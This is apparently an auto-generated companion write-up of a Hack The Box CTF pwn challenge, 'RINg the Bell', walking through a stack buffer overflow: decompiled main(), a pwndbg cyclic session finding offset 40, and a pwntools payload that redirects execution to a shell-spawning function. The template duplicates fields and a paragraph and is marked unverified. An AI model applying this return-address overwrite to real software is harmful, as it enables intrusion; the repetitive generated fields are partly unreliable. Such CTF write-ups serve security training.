# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3F3BC95CAE15916B`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: pwn/RINg the Bell/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/pwn/RINg%20the%20Bell/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

RINg The Bell ​ 15th April 2026 ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Very Easy ​ Classification: Official

## Concept

RINg The Bell ​ 15th April 2026 ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Very Easy ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic C

## Tools

python, pwntools, gdb, checksec

## Phases

### analysis: Disassembly

Starting with main(): The bug is pretty obvious here: buf is 0x20 bytes and read reads up to 0x60 bytes, leading in a massive Buffer Overflow.

```c
0040179b  int32_t main(int32_t argc, char** argv, char** envp)

0040179b  {
004017b1      puts(&data_402070);
004017c5      info("Rin! Ring the bell to call for r…", 0);
004017d4      fflush(__TMC_END__);
004017d9      int64_t buf;
004017d9      __builtin_memset(&buf, 0, 0x20);
0040180a      read(0, &buf, 0x60);
0040181e      info("D-d-did they hear us..?\n", 0);
00401829      return 0;
0040179b  }
```

### analysis: Debugging

Now we are going to find the overflow offset to overwrite the return address. We found the offset at 40 bytes. Now if take a better look at the binary, we see that there is a bell() function that spawns shell. The only thing that's missing, is to find its address to call it. We are going to use pwntools to do this dynamically. The payload looks like this:

```bash
pwndbg> cyclic 200
aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaaaaaanaaaaaaaoaaaaaaapaaaaaaaqaaaaaaaraaaaaaasaaaaaaataaaaaaauaaaaaaavaaaaaaawaaaaaaaxaaaaaaayaaaaaaa

────────────────────────────[ STACK ]────────────────────────────
00:0000│ rsp 0x7fffffffd958 ◂— 0x6161616161616166 ('faaaaaaa')
01:0008│     0x7fffffffd960 ◂— 0x6161616161616167 ('gaaaaaaa')
02:0010│     0x7fffffffd968 ◂— 0x6161616161616168 ('haaaaaaa')
03:0018│     0x7fffffffd970 ◂— 0x6161616161616169 ('iaaaaaaa')
04:0020│     0x7fffffffd978 ◂— 0x616161616161616a ('jaaaaaaa')
05:0028│     0x7fffffffd980 ◂— 0x616161616161616b ('kaaaaaaa')
06:0030│     0x7fffffffd988 ◂— 0x616161616161616c ('laaaaaaa')
07:0038│     0x7fffffffd990 ◂— 1
──────────────────────────[ BACKTRACE ]──────────────────────────
 ► 0         0x401829 main+142
   1 0x6161616161616166
   2 0x6161616161616167
   3 0x6161616161616168
   4 0x6161616161616169
   5 0x616161616161616a
   6 0x616161616161616b
   7 0x616161616161616c

pwndbg> cyclic -o faaaaaaa
Finding cyclic pattern of 8 bytes: b'faaaaaaa' (hex: 0x6661616161616161)
Found at offset 40
```

**Expected:** return address.

### analysis: Debugging (command 2)

Now we are going to find the overflow offset to overwrite the return address. We found the offset at 40 bytes. Now if take a better look at the binary, we see that there is a bell() function that spawns shell. The only thing that's missing, is to find its address to call it. We are going to use pwntools to do this dynamically. The payload looks like this:

```python
r.sendline(b'w3th4nds' * 5 + p64(e.sym.bell))
```

**Expected:** return address.

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `pwn/RINg the Bell/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/pwn/RINg%20the%20Bell/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
